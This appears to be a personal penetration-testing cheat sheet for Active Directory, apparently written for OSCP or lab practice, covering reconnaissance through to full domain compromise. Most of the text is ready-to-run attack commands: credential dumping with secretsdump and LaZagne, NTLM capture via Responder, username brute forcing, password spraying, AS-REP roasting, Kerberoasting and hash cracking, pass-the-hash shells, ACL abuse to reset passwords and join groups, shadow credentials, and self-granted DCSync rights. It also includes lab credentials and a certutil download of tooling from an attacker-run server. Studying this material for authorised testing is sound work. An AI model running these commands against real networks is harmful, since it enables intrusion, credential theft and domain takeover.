- Search the filesystem for suspicious files/folders containing potential creds

for any uncommon folder ex. `IT` and the contents of that folder and read the files
The legacy usernames and password is added to the spraying list

if you have any not original file like `windows.old` and if it has sam and system which you can download/transfer back to kali and dump
```
# Extract historical registry hives
reg save C:\windows.old\Windows\System32\config\SAM SAM_old
reg save C:\windows.old\Windows\System32\config\SYSTEM SYSTEM_old
```
then : 
```
impacket-secretsdump -sam SAM_old -system SYSTEM_old LOCAL
# Extract secrets from historical registry hives
```

----

enumerate the smb shares

---

Check for scheduled tasks , windows patches

---------

login to domain admin

-------

(CAN SKIP)
dump ntds for hashes of all the users in the entire domain

---

lazagne:
```
.\lazagne.exe all
```

## ==🟢Tools Setup & Run :== 

#### ==🔴Bloodhound CE (Preferred) :==

==🔴FIRST TIME INSTALL : ==

Make sure you have:
```
sudo apt install docker.io
sudo apt install docker-compose
```
Then run :
```
curl -L https://ghst.ly/getbhce -o docker-compose.yml
sudo docker-compose pull
sudo docker-compose up -d
sudo docker-compose logs bloodhound | grep -i passw
```
Find `Initial Password Set To:`
It will give you a password , something like :
```
lbBmUvrvBsWBkMGHi7A2SViJYoS8eqvD
```
then go to http://127.0.0.1:8080 with user `admin` and `password` u got

==🔴MAKE SURE YOU DON'T HAVE BURP SUITE RUNNING BECAUSE IT WILL TAKE THE SAME PORT==

==🔴AFTER INSTALLING RUN AND SHUTDOWN :==

Important: If you don't remember which directory contains the Compose file, run:
```
find ~ -name docker-compose.yml 2>/dev/null
```
Open Kali terminal in the directory containing `docker-compose.yml`:
Start BloodHound :
```
cd ~/Downloads
sudo docker-compose up -d
```
Replace `~/bloodhound` with the directory where you saved your Compose file.

Then open **http://127.0.0.1:8080** in your browser.
Username: admin
Password: Generated during initial setup.

Stop BloodHound
```
sudo docker-compose down
```


#### ==🔵bloodhound installation==

###### Setup : 

sharp hound is data collector ; should be on widows machine
bloodhound is data visualizer ; should be on attacker machine

Download bloodhound from : Source code (zip) : https://github.com/SpecterOps/BloodHound/releases
Download Sharphound from : SharpHound_v2.17.0_windows_x86.zip : https://github.com/SpecterOps/SharpHound/releases
###### Sharp hound install and run : 

transfer sharphound to windows : 
```
python3 -m http.server 8000
certutil -f -urlcache http://10.150.71.44:8000/SharpHound.exe SharpHound.exe
```
run sharphound 
```
SharpHound.exe --CollectionMethods all --Domain za.tryhackme.com --ExcludeDCs
```

now transfer the results from sharphound back to linux using smb with authentication : 
On Kali Create a folder:
```
mkdir -p ~/bloodhound-share
```
Start the SMB server:
```
sudo impacket-smbserver share ~/bloodhound-share -smb2support -username labuser -password LabPassword123
```
Leave that terminal running.
On the Windows AD machine
Connect to it:
```
net use \\10.150.71.44\share /user:labuser LabPassword123
```
Then copy:
```
copy 20261008121652_BloodHound.zip \\10.150.71.44\share\
```
###### blood hound install and run : 

Install BloodHound

On Kali:
```
sudo apt update
sudo apt install -y bloodhound
```
Then run the setup:
```
sudo bloodhound-setup
```
Follow the prompts. It will set up the required database components.
###### Start BloodHound

```
sudo bloodhound-setup
```
then
```
sudo bloodhound-start
```
Then launch:
```
bloodhound
```
###### ==🔴If error : ==

if `PostgreSQL collation mismatch` error : 
run:
```
sudo -u postgres psql -d postgres
```
At the PostgreSQL prompt:
```
ALTER DATABASE template1 REFRESH COLLATION VERSION;
ALTER DATABASE postgres REFRESH COLLATION VERSION;
\q
```
Then rerun:
```
sudo bloodhound-setup
```

###### Neo4j login : 

You'll see the Neo4j login.
Use:
```
Username: neo4j
Password: neo4j
```
Neo4j will then force you to choose a **new password**.

Choose one and remember it.
ex. 
```
neo5j
```
###### Update BloodHound's Neo4j password

Open it:
```
sudo nano /etc/bhapi/bhapi.json
```

Change only the Neo4j `"secret"` value to the **new password you created in the Neo4j browser**.
with the **new password you just created**.
Save:
```
Ctrl + O
Enter
Ctrl + X
```
###### Start BloodHound

```
sudo bloodhound-start
```

Log in with the default BloodHound account
```
Email Address: admin
Password: admin
```

Then import your SharpHound ZIP
You already have:
```
20261008121652_BloodHound.zip
```

#### ==🔵bloodhound-python ingestor installation==

Instead of transferring `SharpHound.exe` to Windows and shuffling staging files back and forth, use **`bloodhound-python`** — a remote Python ingestor that authenticates, collects the data itself, and brings it back to Kali.
```
https://github.com/dirkjanm/BloodHound.py/tree/bloodhound-ce
#skip to next step
```

Install
```
pip install bloodhound-ce --break-system-packages
```
run : 
```
bloodhound-ce-python -u 'USERNAME' -p 'PASSWORD' -c All -d 'thm.red' -ns <DC IP>
```
It finds the computer names (`USERPC1`, `USERPC2`, `FRIENDS-DC`) and the domain name:
```
ls
```
It outputs four JSON files — `computers.json`, `domains.json`, `groups.json`, `users.json` — which we upload into the BloodHound GUI (**Upload Data**).

Find all Domain Admins in BloodHound
Now in in bloodhound analysis , we check which all accounts are keberostable
```
under analysis > kerberos interaction > list all kerberoastable account 
```


## ==🟢Initial Access :== 

==🔴First step is to Add the domain and domain controller to /etc/hosts and remove previous one also==
```
echo "<DC IP> DC01.certified.htb certified.htb" | sudo tee -a /etc/hosts
#skip dc name if you don't have
sudo nano /etc/hosts
```
#### ==🔵Enumerate the Domain Controller==

First scan the network you are in to see how many hosts and which all hosts are there
to see the current route :
```
ip a
```
if you are on vpn choose `tun0` if you are running machine locally choose `eth0`
if you get `10.0.2.3/24` make it `10.0.2.0/24`
then run : 
```
netexec smb 10.0.2.0/24 #run it a couple of times
nmap -T5 10.0.2.0/24
```

==🔴If you want to scan a list of ip's : 
```
-iL IPLIST.txt
```
then run : 
```
nmap -p- -Pn -iL IPLIST.txt -v --min-rate 1000 --max-rtt-timeout 1000ms --max-retries 5 -oN nmap_ports.txt && sleep 5 && nmap -Pn -iL IPLIST.txt -sV -sC -v -oN nmap_sVSc.txt
```
SEE FOR WHICH IP IS PORT 88 (KERBEROS) OPEN , THAT IS THE DC==
```
netexec smb iplist.txt
```

```
sudo nmap --min-rate 10000 -sCV -p- -Pn <DC IP>
sudo nmap -A -vv -p- -T5 -sC -Pn <DC IP>
```
- **Port 53 (DNS)** — open → confirms this is a DC (DNS running).
- **Port 88 (Kerberos)** — open → Kerberos authentication is active, enabling ticket-based attacks and enumeration.
- **Ports 445 & 139 (SMB)** — open.
- **Port 3389 (RDP)** — open → RDP possible.
- **Ports 389 & 636 (LDAP/LDAPS)** — 389 unencrypted, 636 encrypted (LDAPS). Further confirms the DC role.
- **5985** – WinRM (`Microsoft Windows WinRM`)
We get the domain FQDN:
```
FRIENDS.local
```

==🔴Get domain name IF SMB is open==
```
nxc smb 10.48.142.135
crackmapexec smb 10.48.142.135
```

also enumerate using : 
```
enum4linux <DC IP>
```
we get hostname of DC i.e `FRIENDS-DC` : 
we get `Domain Name` and `Domain Sid` also : 

Scan the client machines (in parallel)
```
nmap -A -vv -p- -T5 -sC -Pn <Machine1 IP>
nmap -A -vv -p- -T5 -sC -Pn <Machine2 IP>
```
from nmap we get the computer name for machine 1 (.130)
```
USERPC2
```
RDP is open on one of the machines 

#### ==🔵Intercept authentication : ==

Responder is allowed on OSCP , it's just that spoofing with it is not allowed
so always if using in exam , use 
```
responder -I tun0 -A -v
```
`-A` : analysed
`-v` : verbose

General syntax : 
```
responder -I tun0 -v
```

In the url bar , send following payload
```
http://school.flight.htb/index.php?view=//<kali ip>/htb

#ex. http://school.flight.htb/index.php?view=//10.10.14.59/test
#ex. \\10.10.14.59\test
```
You will get the NTLM hash

crack hash :
```
john hash --wordlist=/usr/share/wordlists/rockyou.txt
```

#### ==🔵RID Brute Forcing :==

==🔴Works only if in SMB , the `$IPC` share is readable.==
NetExec asks Windows : What account belongs to RID 1001?
Windows looks up the SID : `S-1-5-21-...-1001` and tells which username belongs to that RID

```
netexec smb 10.49.137.131 -u 'guest' -p '' --rid-brute
```
All entries with `sidtypeuser` are usernames

For user `guest`
```
netexec smb 10.129.95.210 -u 'guest' -p '' --rid-brute | grep -i 'sidtypeuser' | awk '{print $6}' | cut -d '\' -f2 | tee userlist2.txt
```

For anonymous user ``
```
netexec smb 10.129.95.210 -u '' -p '' --rid-brute | grep -i 'sidtypeuser' | awk '{print $6}' | cut -d '\' -f2 | tee userlist2.txt
```

#### ==🔵Find all usernames from the website (see http running) :==

Search on every page on the website , top to bottom for any persons username or email 

Do directory brute forcing also 

#### ==🔵Directory brute forcing : ==

RUN AGAINST ALL PORTS RUNNING HTTP
Quick initial scan : 
==🔴See the status code , not the link on the right==
```
sudo gobuster dir -w /usr/share/wordlists/dirb/common.txt -t 50 -u <IP>
```
==🔴After you find a directory then recursively brute force that sub-directory again
then check those also==

If found nothing , then try bigger wordlist :
```
sudo gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 50 -u <IP>
```
==🔴After you find a directory then recursively brute force that sub-directory again==

==🔴If IT IS ON A SPECIFIC PORT :==
```
sudo gobuster dir -w /usr/share/wordlists/dirb/common.txt -t 50 -u http://10.48.176.186:49663
```

PHP website with more thorough enumeration : 
```
sudo gobuster dir -w /usr/share/wordlists/dirb/common.txt -x html,txt,php -u <IP>
```

```
sudo gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x html,txt,php -u <IP>
```
or use `/usr/share/wordlists/dirb/big.txt`

#### ==🔵SMB (Port 139/445)==

==🔴FIND AND NOTE DOWN ALL THE USERNAMES YOU FIND HERE==

==🔵Get domain name==
```
nxc smb 10.48.142.135
crackmapexec smb 10.48.142.135
```

==🔵List available shares with netexec (preferred) :==
For anonmymous user
```
netexec smb <DC IP> -u '' -p '' --shares
```
Check for `guest` user also
```
netexec smb <DC IP> -u 'guest' -p '' --shares
```
If you have credentials :
```
netexec smb <DC IP> -u '<username>' -p '<password>' --shares
```

==🔵spider all the files in the share :==
```
netexec smb <DC IP> -u 'guest' -p '' --shares --spider <SHARE NAME> --regex .
```

==🔵if you want to download all the files in all the shares you found ==
IN THE `EXCLUDE_FILTER` options , add all those shares you don't want files of
```
netexec smb <DC IP> -u 'guest' -p '' --shares -M spider_plus -o DOWNLOAD_FLAG=True OUTPUT_FOLDER='.' EXCLUDE_FILTER='PRINT$','IPC$','SYSVOL','NETLOGON'
```


==🔵List available shares with smbclient (if netexec didn't work) :==
Anonymous SMB access
```
smbclient -L //10.48.176.186 -N
```
Login with `guest` user :
```
smbclient -L //10.49.149.41 -U 'guest'
```
If you have credentials :
```
smbclient -L //10.49.149.41 -U '<username>' --password '<password>'
```


==🔵If a share appears , connect to it :==
```
smbclient //10.49.149.41/<share name> -N
smbclient //10.49.149.41/Docs -U 'guest'
```
If the connection succeeds, enter :
```
ls
```
==🔴SEE WHICH ALL FOLDERS/FILES HAVE SIZE "0" , IGNORE THEM==
to get all files :
```
mget *
# then enter "y"
```
Download the file :
```
get passwords.txt
```
then read the file on your kali folder

----

==🔵use cyberchef magic to decode it==
If the password is in base 64 , decode it line by line using :
```
echo "<encoded string>" | base64 -d
```

----

==🔵Connect to the `Replication` share:==
At the SMB prompt, recursively download its files:
```
recurse ON
prompt OFF
mget *
exit
```
Now back in kali , go to the folder where we downloaded the folder
```
cd <folder name>
```
Find the Group Policy Preferences XML file:
```
find . -type f \( \
  -iname '*.xml' -o -iname '*.txt' -o \
  -iname '*.ini' -o -iname '*.config' -o \
  -iname '*.ps1' -o -iname '*.bat' -o \
  -iname '*.vbs' -o -iname '*.inf' -o \
  -iname '*.json' -o -iname '*.yml' -o \
  -iname '*.yaml' -o -iname '*.csv' -o \
  -iname '*.ods' -o -iname '*.xlsx' -o \
  -iname '*.kdbx' -o -iname '*.pfx' -o \
  -iname '*.p12' -o -iname '*.log' \
\) -print
```
==🔴`.xml` are important ones==
The important path is usually :
```
active.htb/Policies/{31B2F340-016D-11D2-945F-00C04FB984F9}/MACHINE/Preferences/Groups/Groups.xml
```
Inspect it:
```
cat ./active.htb/Policies/{31B2F340-016D-11D2-945F-00C04FB984F9}/MACHINE/Preferences/Groups/Groups.xml
```
Look for the `cpassword` attribute and associated username. This is the GPP credential exposure that enables the next step.

Decrypt the GPP password
Install the utility if necessary:
```
sudo apt update
sudo apt install gpp-decrypt
```
Decrypt the value found in `Groups.xml`:
```
gpp-decrypt 'edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ'
```

Validate credentials and enumerate shares
```
nxc smb "<DC IP>" -u 'SVC_TGS' -p 'GPPstillStandingStrong2k18' --shares
```
Inspect readable shares and user directories:
```
smbclient "//<DC IP>/Users" -U 'SVC_TGS'
```
Then try kerberoasting


#### ==🔵LDAP (Port 389) :==

==🔵Authenticated LDAP enumeration==
see the DECRIPTION AND USERNAME of all 
zoom out and print in a line and see
==🔴IF YOU GOT A USERNAME AND PASSWORD , TRY IT HERE FIRST==
```
netexec ldap <DC IP> 10.49.180.142 -u lparker -p '!!abbylvzsvs2k6!' --users
```
can also do it over : 
```
netexec smb <DC IP> -u lparker -p '!!abbylvzsvs2k6!' --users
```

then add all new usernames to the existing users file

If using proxy chains , add in starting : 
```
proxychains -q <command>
```


==🔵Anonymous LDAP Username enumeration==
see the DECRIPTION AND USERNAME of all 
==🔴zoom out and print in a line and see the description also==
```
netexec ldap 10.129.95.210 -u '' -p '' --users
```
If you found usernames , put all into a file :
```
netexec ldap 10.129.95.210 -u '' -p '' --users | awk '{print $5}' | fgrep -v '[*]' | tee users2.txt
```

==🔵LDAP search with `ldapsearch` for Descriptions==
change dc name here and ip also , not port
```
ldapsearch -x -H ldap://10.48.164.235:389 -b "dc=thm,dc=local" | grep description
```

#### ==🔵NFS (Port 2049) :==

```
apt install nfs-common
```

show you available shares (example /home)
```
showmount -e 10.48.163.68
```

make a new folder
```
sudo mkdir /mnt/new_back
```

mount the available NFS folder to our made folder:
```
sudo mount -t nfs 10.48.163.68:/users /mnt/new_back -o nolock
```

see the contents of the folder mounted :
```
sudo ls -la /mnt/new_back
```

#### ==🔵Generate AD specific usernames from all the names you found :==

Generate AD specific usernames from all the names you found
https://github.com/mohinparamasivam/AD-Username-Generator/tree/master

make a name list 
```
gedit names.txt
```
and in file put it in format , on new lines :
```
1. <first name> <last name>
```
run :
```
python3 username-generate.py -u names.txt -o testusernames.txt
```

#### ==🔵Brute force usernames (Kerbrute) :==

Download Kerbrute
```
wget https://github.com/ropnop/kerbrute/releases/latest/download/kerbrute_linux_amd64

chmod +x kerbrute_linux_amd64
```

Use your custom username list if you have 
run : 
```
./kerbrute_linux_amd64 userenum testusernames.txt -d friend.local -t 25 --dc <DC IP>
```

OR

Download Seclists > Usernames > xato-net-10-million-usernames.txt
```
wget https://github.com/danielmiessler/SecLists/blob/master/Usernames/xato-net-10-million-usernames.txt
```
then run :
```
./kerbrute_linux_amd64 userenum xato-net-10-million-usernames.txt -d friend.local -t 25 --dc <DC IP>
```

from kerbrute ,we get a valid username 
note down all the usernames ans password you are getting in a file
```
gedit usernames.txt
```

#### ==🔵Password Spraying (password reuse : If you have a password of any user and a username list):==

Remember to ADD also , after trying normally: 
```
--local-auth
```

For hash, replace `-u` with : 
```
-H 9d1c55124d470f248598be547c130dc4
```
Use only NTLM hash from `Username:RID:LM_HASH:NTLM_HASH`

==🟡Check where it says `(Pwn3d!)` means it is local administrator there==

==🔴if you have both username list and password list and have multiple IPs (machines to test on) :==
DOESN'T WORK EVERY TIME , BETTER TRY MANUALLY ON EACH IP
==🔴For smb : ==
```
netexec smb iplist.txt -d hack-academy.local -u users.txt -p passwords.txt  --continue-on-success
# | grep -vi STATUS_LOGON_FAILURE
```
==🔴then try for rdp also :==
```
netexec rdp iplist.txt -d hack-academy.local -u users2.txt -p passwords.txt  --continue-on-success
```
==🔴then try for winrm also :==
```
netexec winrm iplist.txt -d hack-academy.local -u users2.txt -p passwords.txt  --continue-on-success
# if it uses a non default port (from nmap scans rdp) ; add in last : --port 13389
```

---

ldap :
```
netexec ldap 10.10.175.62 -u users.txt -H unique_hashes.txt --continue-on-success
```
wmi : 
```
netexec wmi 10.10.175.62 -u users.txt -H unique_hashes.txt --continue-on-success
```

#### ==🔵AS-REP roasting (For users)==

Target : Accounts without Kerberos pre-authentication
What you obtain : An encrypted authentication response

```
impacket-GetNPUsers vulnnet-rst.local/ -dc-ip 10.48.142.135 -usersfile usernames.txt -no-pass
```
Pre-authentication is disabled for `<username>` we get its hash:
Copy the full hash (from `$krb5` to the end) into a file:
```
gedit hash.txt
```
crack hash : 
```
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt --format=krb5asrep 
```

---------

OR 

==🔴if using port forwarding : ==
```
proxychains -q netexec ldap 10.0.2.4 -u lcarter -p 'Awesome!' --asrep --dns-server 10.0.2.4
```
DC IP here

-----

OR 

If you want to use `Rubeus`
download `Rubeus.exe` from
```
https://github.com/r3motecontrol/Ghostpack-CompiledBinaries
```
transfer `Rubeus.exe` to the windows victim 
In powershell
```
.\Rubeus.exe asreproast /outfile:hashes.txt
```
or you can remove the outfile as well
```
cat .\hashes.txt
```

#### ==🔵Kerberoasting (For services) : ==

Target : Accounts associated with Service Principal Names (SPNs)
What you obtain : An encrypted service ticket
Any authenticated domain user can request a Kerberos service ticket (TGS) for that SPN. Part of that ticket is encrypted with the service account’s password hash

In bloodhound > go to kerberoastable accounts :
`krbtgt` is by default and is present on every domain 
other one — a custom service account with an SPN set up
We have to do kerberoasting for it

```
impacket-GetUserSPNs -request -dc-ip <DC IP> friends.local/<username of user>
```
Enter the user's password when prompted. 
NOTICE THE `ServicePrincipalName`  & THE `Name` OF SERVICE
We get the service account's TGS hash:
OR 
```
netexec ldap 10.0.2.4 -u emiller -p 'raymond1:P' --kerberoast a --dns-server <DC IP>
```
OR 
download `Rubeus.exe` from
```
https://github.com/r3motecontrol/Ghostpack-CompiledBinaries
```
transfer `Rubeus.exe` to the windows victim 
In powershell
```
.\Rubeus.exe asreproast /outfile:hashes.txt
```
or you can remove the outfile as well
```
cat .\hashes.txt
```


Copy the full hash (from `$krb5asrep` to the end) into a file:
```
nano hello
```
now we crack the hash 
```
john --format=krb5tgs hello --wordlist=/usr/share/wordlists/rockyou.txt
```
we get the service account password

#### ==🔵Loot the SMB shares for a leaked credential : ==

Previously we logged into SMB as `anonmymous`
now use all the `usernames` and `passwords` you have got till now to login in
both user accounts and service accounts are included

Which shares exist, and what permissions can I use?
```
crackmapexec smb 10.48.155.187 -u 'svc-admin' -p 'management2005' --shares
```

Can I connect to this particular share and inspect its contents?
```
smbclient -U 'spookysec.local\svc-admin' //10.48.155.187/<share name>
```
look if you find any credentials in any files

DECODE IN CYBERCHEF IF YOU GET ANY ENCODED STRINGS

#### ==🔵Login to user : ==

==🔴TRY BOTH WINRM AND RDP :==

==🔵evil-winrm (port 5985 : HTTP / 5986 : HTTPS) : ==
login to the user :
```
evil-winrm -i 10.48.131.119 -u 'a-whitehat' -p 'bNdKVkjv3RR9ht'
```
if evil-winrm doesn't work , check if rdp port is open and try that now
If this doesn't work , move to next 

==🔵evil-winrm (if it is using a different port )(port 5986 : HTTPS) : ==
login to the user :
```
evil-winrm -i 10.48.131.119 -u 'a-whitehat' -p 'bNdKVkjv3RR9ht' -S -P 5986
```
if evil-winrm doesn't work , check if rdp port is open and try that now
If this doesn't work , move to next 

==🔵Login to user (RDP) (port 3389)(try remmina if xfreerdp doesn't work, also try xfreerdp3): ==
BLACK SCREEN : lower mtu to 1000
```
xfreerdp /v:<Windows_IP> /u:<USERNAME> /p:<PASSWORD> /cert:ignore /dynamic-resolution
```
example :
```
xfreerdp /v:10.0.0.35 /u:Administrator /p:'Richmond!' /cert:ignore /dynamic-resolution
```

==🔵Login to user (RDP) (if it is using a different port ) : ==
you will find from nmap scans on the machines , if another port tell you `rdp-ntlm-info:`
If it is using non default rdp port
```

```


==🔵Win-rm if you have a certificate and a key : ==
Connect through WinRM over HTTPS
Lab uses WinRM over HTTPS on port `5986`, so specify SSL with Evil-WinRM:
```
evil-winrm -i "$TARGET_IP" \
  -S -P 5986 \
  -u legacyy \
  -c cert.pem \
  -k key.pem
```
Verify the account:

#### ==🔵Pass-the-Hash : ==

`username:RID:LM_hash:NT_hash:::`

##### ==🔴TRY ALL 3 : WINRM , SMB , WMI/RPC ==

==🔵Uses WinRM to authenticate with the NTLM hash and  :==
Gives PowerShell
```
evil-winrm -i <MACHINE_IP> -u 'Administrator' -H '<NT_HASH>'
```
PUT ONLY THE NT HASH
KEEP THE `' '` AS IT IS

==🔵Uses SMB to authenticate with the NTLM hash :==
Gives Command shell
```
impacket-psexec CONTROLLER.local/administrator@<DC_IP> -hashes :<NT_HASH>
```
OR
```
impacket-psexec 'CONTROLLER.local/administrator@<TARGET_IP>' -hashes '<LM_HASH>:<NT_HASH>'
```

==🔵using RPC/WMI:==
```
impacket-wmiexec corp.local/Administrator@<TARGET_IP> -hashes :<NT_HASH>
```

==🔵To crack the hash :==
Copy the `NT_HASH` into a file:
```
nano hello
```
now we crack the hash 
```
john hello --wordlist=/usr/share/wordlists/rockyou.txt
```
we get the service account password

## ==🟢Privilege Escalation :==

World writeable :
```
cd C:\Windows\Tasks (Preferred)
cd C:\Windows\Temp
```
### ==🔵BloodHound : ==
##### ==🔴Setup : ==

```
sudo docker-compose up -d
sudo docker-compose down
```
then go to http://127.0.0.1:8080

==🔴COLLECT AD DATA==

also , now since you have got the some user's `usernames` and `passwords` , use bloodhound to map the AD

COLLECT AD DATA FIRST as `<username>` :
```
bloodhound-python -u '<USERNAME>' -p '<PASSWORD>' -d vulnnet-rst.local -ns <DC IP> -c All --zip
```
if this not work then : 
```
netexec ldap <DC IP> -u '<USERNAME>' -p '<PASSWORD>' --bloodhound --collection All --dns-server <DC IP>
```

==🔴then copy the `.zip` to curent folder==
```
cp <ZIP PATH> .
```

==🔵IF YOU ARE DOING PORT FORWARDING THEN : ==
```
proxychains -q netexec ldap <DC IP> -u '<USERNAME>' -p '<PASSWORD>' --bloodhound --collection All --dns-server <DC IP> --dns-tcp
```

------

If you want to collect data using sharphound : 
this will require access to the host 

Start bloodhound > on left in `Download collectors`  > download sharphound

unzip it 

then transfer `sharphound.exe` to windows 

run : 
```
.\SharpHound.exe -c All
```

now transfer the collected data zip back to kali 
```
abc_bloodhound.zip
```

##### ==🔴Queries to run :==
1. Dangerous Privileges > Principals with DCSync privileges (see all users which have the privilege)
2. Kerberoastable users -> crack hash
3. as-rep roastable users
4. Shortest paths to Domain Admins
5. see all domain admins usernames
6. on profile of owned account , check for outbound object control
7. see if the user is a member of BACKUP OPERATOR (check from bloodhound)
8. Shortest Path to High Value targets
9. shortest path from owned objects (remember to add all accounts you have access to owned)
10. See if you find any CA (certificate authority)

SKIP THESE RELATIONS : 
11. Contains
12. MemberOf

==🔴select all the users and services you have both `usernames` and `passwords` for and see==

##### ==🔴WriteOwner==

USE ONLY ORIGINAL NAMES AND NOT DISPLAY NAMES
###### ==🔵OVER A USER  : ==

make yourself the owner of the first first
```
impacket-owneredit -action write \
  -new-owner '<attacker username>' \
  -target '<victim username>' \
  -dc-ip <DC IP> \
  '<DOMAIN NAME>'/'<attacker username>':'<attacker password>'
```

grant yourself the GenericAll permission over the object :
```
impacket-dacledit -action write \
  -rights FullControl \
  -principal '<attacker username>' \
  -target '<victim username>' \
  -dc-ip <DC IP> \
  '<DOMAIN NAME>'/'<attacker username>':'<attacker password>'
```

NOW PERFORM THE ATTACK : 

==🔴ATTACK 1 : CHANGE THE PASSWORD OF THE VICTIM USER : ==

Change the password of victim : 
```
net rpc password "<victim username>" "<victim new password>" -U "<DOMAIN NAME>"/"<attacker username>"%"<attacker password>" -S "<DC IP>"
```

Check if it got changed or not :
```
netexec smb iplist.txt -u <victim username> -p '<victim new password>'
```
try again if didnt work with a stronger password

NOW AGAIN DO USERNAME AND PASSWORD SPRAY OVER ALL 3 PROTOCOLS WITH THE NEW USERNAME AND PASSWORD ADDED



==🔴ATTACK 2 : TO GET `NT` hash of the user : ==

Shadow Credentials attack :
when entering username and password/hash see bloodhound again which user you are exactly attacking from

If you have a hash as password :
```
certipy-ad shadow auto -u '<CURRENT USERNAME>'@<DOMAIN NAME> -hashes :<NT HASH> -account '<TAGRET USERNAME>'
```

if you have a password :
```
certipy-ad shadow auto -u '<CURRENT USERNAME>'@<DOMAIN NAME> -p '<CURRENT USER PASSWORD>' -account '<TAGRET USERNAME>'
```
fix the error : `KRB_AP_ERR_SKEW(Clock skew too great)` if it comes

now enumerate for AD CS 

###### ==🔵OVER A GROUP : ==

make ourself owner of the group :
```
impacket-owneredit -action write -new-owner '<CURRENT USERNAME>' -target '<TARGET GROUP NAME>' '<DOMAIN NAME>'/'<USERNAME>':'<PASSWORD>'
```

grant yourself the AddMember permission :
```
impacket-dacledit -action 'write' -rights 'WriteMembers' -principal '<CURRENT USERNAME>' -target-dn '<TARGET GROUP Distinguished Name: SEE FROM BLOODHOUND COMPLETE>' '<DOMAIN NAME>'/'<CURRENT USERNAME>':'<PASSWORD>'
```

add ourself to the group : 
```
net rpc group addmem "<TARGET GROUP USERNAME>" "<CURRENT USERNAME>" -U "<DOMAIN NAME>"/"<CURRENT USERNAME>"%"<PASSWORD>" -S "<DC IP>"
```

Finally, verify that the user was successfully added to the group:
```
net rpc group members "<TARGET GROUP USERNAME>" -U "<DOMAIN NAME>"/"<CURRENT USERNAME>"%"<PASSWORD>" -S "<DC IP>"
```
Note if your username appears in the list or not

##### ==🔴GenericWrite==

Targeted Kerberoast (CAN SKIP)
```
try kerberoasting attack for that account and then try to crack the hash
if it doesn't work move to next option
```

Shadow Credentials attack :
```
certipy-ad shadow auto -u '<CURRENT USERNAME>'@<DOMAIN NAME> -p '<CURRENT USER PASSWORD>' -account '<TAGRET USERNAME>'
```
fix the error : `KRB_AP_ERR_SKEW(Clock skew too great)` if it comes
we get the `NT` hash of the user
##### ==🔴GenericAll (over a user)==

Shadow Credentials attack :
when entering username and password/hash see bloodhound again which user you are exactly attacking from

If you have a hash as password :
```
certipy-ad shadow auto -u '<CURRENT USERNAME>'@<DOMAIN NAME> -hashes :<NT HASH> -account '<TAGRET USERNAME>'
```

if you have a password :
```
certipy-ad shadow auto -u '<CURRENT USERNAME>'@<DOMAIN NAME> -p '<CURRENT USER PASSWORD>' -account '<TAGRET USERNAME>'
```
fix the error : `KRB_AP_ERR_SKEW(Clock skew too great)` if it comes
we get the `NT` hash of the user

##### ==🔴GenericAll (over a group)(ACCOUNT OPERATORS) :==

it means with the current user permission, we can:
1. Change user's group
2. Add a user into a new group including self
3. Create a new user
Now let's check the shortes way to domain admin on bloodhound

==🔴If it has `GenericAll` over a group :==

add the dc ip to `/etc/hosts`
```
sudo nano /etc/hosts
# <DC IP> <DC name>
```
REMEMBER TO REMOVE IT AS WELL AFTER TASK IS DONE

Back on kali : 
add our user to the next target group :
```
net rpc group addmem "TargetGroup:the group you want to be added to" "<username>" -U "DOMAIN"/"<username>"%"<Password>" -S "DomainController"
```
example :
```
net rpc group addmem "Exchange Windows Permissions" "svc-alfresco" -U "htb.local"/"svc-alfresco"%"s3rvice" -S "htb.local"
```

verify that the user was successfully added to the group:
```
net rpc group members "TargetGroup" -U "DOMAIN"/"<username>"%"<Password>" -S "DomainControllerName"
```
example :
```
net rpc group members "Exchange Windows Permissions" -U "htb.local"/"svc-alfresco"%"s3rvice" -S "htb.local"
```
IF IT DOESNT SHOW YOUR USERNAME HERE , THEN RUN THE `ADDMEMBER` COMMAND AGAIN AND THEN AGAIN RUN THE `VERIFY` COMMAND

##### ==🔴WriteDacl (Exchange Windows Permissions)==

###### ==🔴If User has `WriteDacl` over a Group==

Modifying the rights 
Works : 
```
impacket-dacledit -action 'write' -rights 'WriteMembers' -principal 'v.perry' -target 'Helpdesk Users' '172.16.124.200'/'v.perry':'SurfaceConditionMove441'
```

```
dacledit.py -action 'write' -rights 'WriteMembers' -principal 'controlledUser' -target-dn 'groupDistinguishedName' 'domain'/'controlledUser':'password'
```

Adding to the group 
Works : 
```
net rpc group addmem "Helpdesk Users" "v.perry" -U "oscp.exam"/"v.perry"%"SurfaceConditionMove441" -S "172.16.124.200"
```

```
net rpc group addmem "TargetGroup" "TargetUser" -U "DOMAIN"/"ControlledUser"%"Password" -S "DomainController"
```

now we are added to the new group

###### ==🔴If User has `WriteDacl` over the entire `domain name`==

This means If we are part of this group we can grant ourself `DCSync rights`.

on kali :
For `-target-dn` in bloodhound , click on the profile on domain name > `Distinguished Name`
```
impacket-dacledit -action 'write' -rights 'DCSync' -principal '<username>' -target-dn 'DC=htb,DC=local' '<domain name>'/'<username>':'<Password>' -dc-ip <DC IP>
```
example :
```
impacket-dacledit -action 'write' -rights 'DCSync' -principal 'svc-alfresco' -target-dn 'DC=htb,DC=local' 'htb.local'/'svc-alfresco':'s3rvice'
```

==🔴now run DCSync and then pass the hash of administrator==

(FROM PREVIOUS GENERICALL COMMANDS) :

IF IT DOESNT' WORK THEN AGAIN RUN THE `VERIFY` COMMAND TO CHECK OF YOUR USERNAME IS ADDED TO THE GROUP OR NOT
THEN RUN THE `ADDMEMBER` COMMAND AGAIN AND THEN AGAIN RUN THE `VERIFY` COMMAND

### ==🔵DCSync : ==

Domain Admin membership is not required for DCSync.
An account with the necessary directory replication rights can perform it too.

On bloodhound , check for all all usernames (and pass) you got 
Check `Members of`
if it is part of any `Sync` group 
then try DC SYNC

run DCSync attack using Impacket’s `secretsdump.py`:
```
impacket-secretsdump 'hack-academy.local'/'<username>':'<Password>'@<dc ip>
```
OR
```
impacket-secretsdump vulnnet-rst.local/<username>@<target-ip>
```

On top will be the domain administrator hash

Only this category is of our use : 
```
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
```
This dumped NTLM hashes for all domain accounts, including the Administrator.
so we get administrator of DC which is the domain admin


### ==🔵whoami /all (Privileges and groups)==

```
whoami /all
```

Check for 
Unattended Install Files
```
